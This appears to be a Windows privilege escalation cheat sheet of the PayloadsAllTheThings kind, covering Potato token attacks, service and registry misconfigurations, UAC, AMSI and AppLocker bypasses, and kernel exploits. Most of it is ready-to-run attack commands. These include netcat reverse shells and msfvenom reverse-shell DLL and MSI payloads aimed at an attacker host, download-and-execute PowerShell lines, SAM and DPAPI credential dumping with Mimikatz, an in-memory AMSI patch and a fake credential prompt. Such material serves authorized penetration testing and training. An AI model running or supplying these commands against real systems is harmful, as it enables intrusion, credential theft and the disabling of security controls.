# Windows Privilege Escalation

## Summary

Windows privilege escalation leverages misconfigurations in services, registry, scheduled tasks, token handling, and software vulnerabilities to escalate from a standard user to SYSTEM or Administrator. Common vectors include unquoted service paths, weak service permissions, Potato attacks (token impersonation), AlwaysInstallElevated, stored credentials, UAC bypass, kernel exploits, and abusing Windows features like DLL hijacking.

## Tools

| Tool | Description | Usage |
|------|-------------|-------|
| [WinPEAS](https://github.com/carlospolop/PEASS-ng/tree/master/winPEAS) | Comprehensive Windows enumeration | `winpeas.exe quiet fast searchfast cmd` |
| [PowerUp](https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1) | PowerShell privesc checker | `Import-Module .\PowerUp.ps1; Invoke-AllChecks` |
| [Seatbelt](https://github.com/GhostPack/Seatbelt) | C# host security enumeration | `Seatbelt.exe -group=all -full` |
| [SharpUp](https://github.com/GhostPack/SharpUp) | C# port of PowerUp | `SharpUp.exe audit` |
| [PrivescCheck](https://github.com/itm4n/PrivescCheck) | Modern PowerShell enumeration | `Invoke-PrivescCheck -Extended -Report report -Format HTML` |
| [BeRoot](https://github.com/AlessandroZ/BeRoot) | Automated privesc path finder | `beRoot.exe` |
| [accesschk](https://docs.microsoft.com/en-us/sysinternals/downloads/accesschk) | Sysinternals ACL checker | `accesschk.exe -uwcqv "Everyone" *` |
| [Watson](https://github.com/rasta-mouse/Watson) | Enumerate missing KB patches | `Watson.exe` |

## Initial Enumeration

```powershell
# System info
systeminfo
hostname
whoami /all
whoami /priv

# Network
ipconfig /all
netstat -ano
route print
arp -a

# Users and groups
net user
net localgroup administrators
net user <username>
query user

# Running processes / services
tasklist /svc
wmic service list brief
Get-Service | Where-Object {$_.Status -eq "Running"}

# Installed software
wmic product get name,version
Get-ItemProperty "HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\*" | Select DisplayName,DisplayVersion

# Scheduled tasks
schtasks /query /fo LIST /v
Get-ScheduledTask | Where-Object {$_.State -ne "Disabled"}

# Check for hotfixes
wmic qfe list
systeminfo | findstr /B /C:"KB"
```

## Token Impersonation / Potato Attacks

Token impersonation exploits Windows' handling of NTLM authentication and COM objects to escalate from a service account (with `SeImpersonatePrivilege` or `SeAssignPrimaryTokenPrivilege`) to SYSTEM.

### Check Privileges

```powershell
whoami /priv
# Look for:
# SeImpersonatePrivilege   — Impersonate a client after authentication
# SeAssignPrimaryTokenPrivilege — Replace a process level token
```

### JuicyPotato (Windows Server 2008-2016, Windows 7-10 pre-1809)

```powershell
# Requires SeImpersonatePrivilege or SeAssignPrimaryTokenPrivilege
JuicyPotato.exe -l 1337 -p c:\windows\system32\cmd.exe -a "/c c:\temp\nc.exe ATTACKER 4444 -e cmd.exe" -t *

# With specific CLSID (try different ones if default fails)
JuicyPotato.exe -l 1337 -p cmd.exe -a "/c whoami > c:\temp\whoami.txt" -t * -c {F87B28F1-DA9A-4F35-8EC0-800EFCF26B83}
```

### PrintSpoofer (Windows 10, Server 2016/2019)

```powershell
# Abuses the print spooler service
PrintSpoofer.exe -i -c cmd
PrintSpoofer.exe -c "c:\temp\nc.exe ATTACKER 4444 -e cmd.exe"
```

### GodPotato (Windows 8-11, Server 2012-2022)

```powershell
# Works on modern Windows where other Potatoes fail
GodPotato.exe -cmd "cmd /c whoami"
GodPotato.exe -cmd "cmd /c c:\temp\nc.exe ATTACKER 4444 -e cmd.exe"
```

### SweetPotato

```powershell
SweetPotato.exe -p c:\temp\nc.exe -a "ATTACKER 4444 -e cmd.exe"
```

### RoguePotato (Windows 10 1809+, Server 2019)

```powershell
# Requires a machine you control for the OXID resolver
# On attacker: socat tcp-listen:135,reuseaddr,fork tcp:TARGET:9999
RoguePotato.exe -r ATTACKER_IP -e "cmd /c whoami > c:\temp\whoami.txt" -l 9999
```

### SharpEfsPotato

```powershell
SharpEfsPotato.exe -p C:\Windows\system32\WindowsPowerShell\v1.0\powershell.exe -a "whoami | Set-Content C:\temp\whoami.txt"
```

## Service Misconfigurations

### Unquoted Service Paths

```powershell
# Find unquoted paths
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\" | findstr /i /v """

# PowerShell
Get-WmiObject win32_service | Where-Object {$_.PathName -notlike "C:\Windows*" -and $_.PathName -notlike '"*'} | Select Name,PathName,StartMode

# Example: path is C:\Program Files\My App\service.exe
# Windows tries in order:
#   C:\Program.exe
#   C:\Program Files\My.exe
#   C:\Program Files\My App\service.exe
# Place malicious exe at C:\Program.exe or C:\Program Files\My.exe

# Restart service
sc stop VulnService
sc start VulnService
# Or reboot if AutoStart
shutdown /r /t 0
```

### Weak Service Permissions (Service DACL)

```powershell
# Check service permissions
accesschk.exe -uwcqv "Everyone" * /accepteula
accesschk.exe -uwcqv "Authenticated Users" * /accepteula
accesschk.exe -uwcqv "Users" * /accepteula
sc qc VulnService

# If SERVICE_CHANGE_CONFIG is available:
sc config VulnService binpath="cmd /c net localgroup administrators user /add"
sc stop VulnService
sc start VulnService

# Or for reverse shell:
sc config VulnService binpath="C:\temp\nc.exe ATTACKER 4444 -e cmd.exe"
sc stop VulnService
sc start VulnService
```

### Weak Service Binary Permissions

```powershell
# Check if service binary is writable
icacls "C:\Program Files\VulnApp\service.exe"
accesschk.exe -quvw "C:\Program Files\VulnApp\service.exe"

# If writable, replace with malicious binary
move "C:\Program Files\VulnApp\service.exe" "C:\Program Files\VulnApp\service.exe.bak"
copy C:\temp\malicious.exe "C:\Program Files\VulnApp\service.exe"
sc stop VulnService
sc start VulnService
```

### DLL Hijacking

```powershell
# Use Process Monitor (Procmon) to find missing DLLs
# Filter: Result = NAME NOT FOUND, Path ends with .dll

# Common DLL search order (without SafeDllSearchMode):
# 1. Application directory
# 2. Current directory
# 3. System directory
# 4. 16-bit system directory
# 5. Windows directory
# 6. PATH directories

# Generate malicious DLL
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f dll -o hijack.dll

# Or C source for a simple DLL:
# BOOL APIENTRY DllMain(HMODULE h, DWORD reason, LPVOID lp) {
#     if (reason == DLL_PROCESS_ATTACH)
#         system("cmd /c net localgroup administrators user /add");
#     return TRUE;
# }

# Place in writable directory that's searched before the real DLL
```

## Registry Exploits

### AutoRuns

```powershell
# Check registry autorun entries
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
reg query HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce

# Check permissions on autorun binaries
accesschk.exe -wvu "C:\Program Files\AutoRunApp\autorun.exe"

# If writable, replace binary
copy C:\temp\malicious.exe "C:\Program Files\AutoRunApp\autorun.exe"
# Triggered on next login
```

### AlwaysInstallElevated

```powershell
# Check if enabled (both must be 1)
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

# If both return 0x1, generate malicious MSI:
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f msi -o shell.msi

# Install as SYSTEM
msiexec /quiet /qn /i shell.msi
```

## Stored Credentials

### cmdkey / runas

```powershell
# List saved credentials
cmdkey /list

# If credentials are stored:
runas /savecred /user:admin "cmd.exe /c whoami > C:\temp\whoami.txt"
runas /savecred /user:DOMAIN\admin "cmd.exe /c net localgroup administrators user /add"
```

### SAM and SYSTEM Files

```powershell
# Check for backup copies
dir C:\Windows\Repair\SAM
dir C:\Windows\System32\config\RegBack\SAM

# Volume Shadow Copy
vssadmin list shadows
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\windows\system32\config\SAM C:\temp\SAM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\windows\system32\config\SYSTEM C:\temp\SYSTEM

# Extract hashes (on attacker)
impacket-secretsdump -sam SAM -system SYSTEM LOCAL
```

### DPAPI Credential Extraction

```powershell
# Find DPAPI blobs
dir /s /b C:\Users\*\AppData\Local\Microsoft\Credentials\*
dir /s /b C:\Users\*\AppData\Roaming\Microsoft\Credentials\*

# Use Mimikatz
mimikatz# dpapi::cred /in:C:\Users\user\AppData\Local\Microsoft\Credentials\<GUID>
mimikatz# dpapi::masterkey /in:C:\Users\user\AppData\Roaming\Microsoft\Protect\<SID>\<GUID> /rpc
```

### Registry Credentials

```powershell
# Autologon credentials
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword

# VNC passwords
reg query "HKCU\Software\ORL\WinVNC3\Password"
reg query "HKLM\SOFTWARE\RealVNC\WinVNC4" /v password

# PuTTY saved sessions
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s

# SNMP community strings
reg query "HKLM\SYSTEM\CurrentControlSet\Services\SNMP\Parameters\ValidCommunities"
```

### Other Credential Locations

```powershell
# Unattend.xml / sysprep files
findstr /si password *.xml *.ini *.txt *.cfg
dir /s /b C:\*unattend.xml C:\*sysprep.inf C:\*web.config

# IIS web.config
type C:\inetpub\wwwroot\web.config | findstr connectionString

# WiFi passwords
netsh wlan show profiles
netsh wlan show profile name="SSID" key=clear

# PowerShell history
type C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

## Scheduled Tasks

```powershell
# List tasks with detailed info
schtasks /query /fo LIST /v | findstr /i "task\|run\|author\|logon"

# Check writable task binaries
# For each task, check if the action binary is writable
icacls "C:\path\to\task\binary.exe"

# If writable, replace binary and wait for trigger
# Or create new task if permissions allow
schtasks /create /tn "EvilTask" /tr "C:\temp\nc.exe ATTACKER 4444 -e cmd.exe" /sc onlogon /ru SYSTEM
```

## UAC Bypass

### Check UAC Settings

```powershell
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin
# 0 = no prompt, 1 = prompt on secure desktop, 2 = prompt, 5 = default
```

### fodhelper.exe Bypass (Windows 10)

```powershell
# fodhelper.exe is auto-elevated and reads from HKCU
reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /d "cmd.exe" /f
reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /v DelegateExecute /t REG_SZ /d "" /f
fodhelper.exe
# Cleanup
reg delete HKCU\Software\Classes\ms-settings /f
```

### eventvwr.exe Bypass

```powershell
reg add HKCU\Software\Classes\mscfile\shell\open\command /d "cmd.exe" /f
eventvwr.exe
reg delete HKCU\Software\Classes\mscfile /f
```

### computerdefaults.exe Bypass

```powershell
reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /d "powershell -ep bypass -c IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER/shell.ps1')" /f
reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /v DelegateExecute /t REG_SZ /d "" /f
computerdefaults.exe
```

### UACME

```powershell
# Collection of 70+ UAC bypass methods
Akagi64.exe <method_number> "cmd.exe"
# Method 23: sdclt.exe
# Method 33: fodhelper.exe
# Method 61: sspi datagram
```

## Kernel Exploits

| CVE | Affected | Name | Tool |
|-----|----------|------|------|
| MS16-032 | Windows 7-10, Server 2008-2012 | Secondary Logon Handle | PowerShell script |
| MS16-098 | Windows 8.1 | afd.sys | Compiled exploit |
| CVE-2020-0787 | Windows 10 | BITS Arbitrary File Move | BitsArbitraryFileMoveExploit |
| CVE-2020-1472 | Domain Controllers | Zerologon | impacket-zerologon |
| CVE-2021-1732 | Windows 10 20H2 | Win32k Elevation | Compiled exploit |
| CVE-2021-36934 | Windows 10 | HiveNightmare/SeriousSAM | HiveNightmare.exe |
| CVE-2021-34527 | All Windows | PrintNightmare | PowerShell / SharpNightmare |
| CVE-2022-21999 | Windows 10/11 | SpoolFool | SpoolFool.exe |

### PrintNightmare (CVE-2021-34527)

```powershell
# Remote (requires creds)
impacket-rpcdump @target | grep MS-RPRN
python3 CVE-2021-34527.py domain/user:password@target '\\ATTACKER\share\evil.dll'

# Local
Import-Module .\CVE-2021-1675.ps1
Invoke-Nightmare -NewUser "hacker" -NewPassword "P@ssw0rd!" -DriverName "PrintMe"
```

### HiveNightmare / SeriousSAM (CVE-2021-36934)

```powershell
# Check if vulnerable (non-admin can read SAM)
icacls C:\Windows\System32\config\SAM
# If BUILTIN\Users has read access:
HiveNightmare.exe
# Extracts SAM, SECURITY, SYSTEM from shadow copies
impacket-secretsdump -sam SAM-haxx -system SYSTEM-haxx -security SECURITY-haxx LOCAL
```

## AMSI Bypass

```powershell
# PowerShell AMSI bypass (patch amsi.dll in memory)
$a=[Ref].Assembly.GetTypes();ForEach($b in $a){if($b.Name -like "*iUtils"){$c=$b}};$d=$c.GetFields('NonPublic,Static');ForEach($e in $d){if($e.Name -like "*Context"){$f=$e}};$g=$f.GetValue($null);[IntPtr]$ptr=$g;[Int32[]]$buf=@(0);[System.Runtime.InteropServices.Marshal]::Copy($buf,0,$ptr,1)

# Alternative: reflection-based
[Runtime.InteropServices.Marshal]::WriteInt32([Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiContext','NonPublic,Static').GetValue($null),0x41414141)

# Base64 obfuscation bypass
$x = [System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("ENCODED_BYPASS"))
IEX($x)
```

## AppLocker Bypass

```powershell
# Check AppLocker rules
Get-AppLockerPolicy -Effective | Select -ExpandProperty RuleCollections

# Common bypass locations (default rules allow)
C:\Windows\Tasks\
C:\Windows\Temp\
C:\Windows\tracing\

# MSBuild bypass
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe payload.xml

# InstallUtil bypass
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=false /U payload.exe

# Regsvr32 bypass (squiblydoo)
regsvr32 /s /n /u /i:http://ATTACKER/payload.sct scrobj.dll

# WMIC bypass
wmic process call create "cmd /c whoami > C:\temp\out.txt"

# rundll32 bypass
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication";document.write();h=new%20ActiveXObject("WScript.Shell").Run("powershell -ep bypass -c IEX(cmd)")
```

## PowerShell Exploitation

### Execution Policy Bypass

```powershell
# Multiple methods
powershell -ep bypass
powershell -exec bypass -File script.ps1
powershell -c "IEX(Get-Content script.ps1 -Raw)"
type script.ps1 | powershell -noprofile -
Get-Content script.ps1 | Invoke-Expression

# From cmd
echo IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER/script.ps1') | powershell -noprofile -
```

### PowerShell Credential Harvesting

```powershell
# Credential prompt phishing
$cred = $host.ui.PromptForCredential('Authentication Required','Enter credentials','','')
$cred.GetNetworkCredential().Password

# Mimikatz via PowerShell
IEX(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Exfiltration/Invoke-Mimikatz.ps1')
Invoke-Mimikatz -DumpCreds
```

## References

- [PayloadsAllTheThings - Windows PrivEsc](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md)
- [HackTricks - Windows PrivEsc](https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/index.html)
- [LOLBAS Project](https://lolbas-project.github.io/)
- [Potato Attacks Compilation](https://jlajara.gitlab.io/Potatoes_Windows_Privesc)
- [PEASS-ng WinPEAS](https://github.com/carlospolop/PEASS-ng/tree/master/winPEAS)
- [FuzzySecurity Windows PrivEsc](https://fuzzysecurity.com/tutorials/16.html)
- [Seatbelt](https://github.com/GhostPack/Seatbelt)
- [UACME](https://github.com/hfiref0x/UACME)
- [PrintNightmare](https://github.com/cube0x0/CVE-2021-1675)
